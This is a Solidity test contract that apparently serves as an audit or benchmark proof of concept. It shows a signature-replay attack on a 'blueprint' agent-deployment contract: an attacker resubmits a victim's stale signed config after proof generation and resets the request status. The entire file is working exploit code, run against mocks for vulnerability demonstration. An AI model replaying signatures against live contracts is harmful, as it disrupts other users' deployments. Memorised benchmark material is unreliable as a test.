// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprintStatus_112_L00_r1 {
    function requestDeploymentStatus(bytes32 requestID)
        external
        view
        returns (uint8 status, address deployWorkerAddr);
}

contract Exploit_112_L00_r1 is ExhibitHarness {
    address private alice;
    address private bob;
    bytes32 private proj;
    bytes32 private req;

    string private constant SERVER = "app.crestal.network";
    string private constant PROPOSAL = "proposal";
    string private constant CONFIG1 = "config1";
    string private constant CONFIG2 = "config2";

    uint8 private constant STATUS_PICKUP = 2;
    uint8 private constant STATUS_GENERATED_PROOF = 5;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin enables the payment token; costs default to zero.
        blueprint.addPaymentAddress(address(mockToken));

        (proj, req) = _createAgent();

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(proj, req);

        bytes memory sig1 = _signConfig(CONFIG1);
        bytes memory sig2 = _signConfig(CONFIG2);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), proj, req, CONFIG1, sig1);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), proj, req, CONFIG2, sig2);

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(proj, req, "proof");

        IBlueprintStatus_112_L00_r1 reader = IBlueprintStatus_112_L00_r1(address(blueprint));
        (uint8 statusBefore,) = reader.requestDeploymentStatus(req);
        assertEq(statusBefore, STATUS_GENERATED_PROOF, "proof not generated");

        // Replay the stale first signature after proof generation.
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), proj, req, CONFIG1, sig1);

        (uint8 statusAfter,) = reader.requestDeploymentStatus(req);
        assertEq(statusAfter, STATUS_PICKUP, "replay did not reset status to Pickup");
    }

    function _createAgent() private returns (bytes32 p, bytes32 r) {
        p = bytes32(uint256(0x1234));
        vm.prank(alice);
        r = blueprint.createAgentWithToken(p, PROPOSAL, address(0), "server", address(mockToken));
    }

    function _signConfig(string memory config) private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, config, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
